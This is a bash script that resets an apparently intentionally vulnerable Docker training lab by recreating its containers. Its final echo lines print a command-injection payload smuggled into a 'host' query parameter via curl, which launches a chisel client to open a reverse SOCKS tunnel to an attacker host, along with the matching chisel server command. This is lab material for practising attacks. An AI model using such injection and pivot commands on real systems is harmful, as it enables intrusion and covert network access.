#!/usr/bin/env bash
# Reset the lab to its "factory" state: recreates every container from its
# image, discarding everything the attacker did at runtime (dropped files,
# running chisel, loaded Redis modules, /tmp/rootbash, extra processes).
# The images (vulns + flags) are NOT rebuilt -> fast.
#
#   ./reset.sh          # fast reset (recreate containers from current images)
#   ./reset.sh --build  # full reset (also rebuild the images from Dockerfiles)
set -euo pipefail
cd "$(dirname "$0")"

if [[ "${1:-}" == "--build" ]]; then
  echo "[*] Full reset: rebuilding images + recreating containers..."
  docker compose up -d --build --force-recreate
else
  echo "[*] Fast reset: recreating containers from current images..."
  docker compose up -d --force-recreate
fi

echo
echo "[*] State:"
docker compose ps
echo
echo "[*] Lab reset. The attacker's pivot (chisel) is gone -> re-launch it:"
echo "    attacker:  chisel server -p 9999 --reverse &"
echo "    via RCE :  curl -s -G http://localhost:8080/ --data-urlencode \\"
echo "               \"host=; setsid /usr/local/bin/chisel client attacker:9999 R:socks >/tmp/c.log 2>&1 &\""
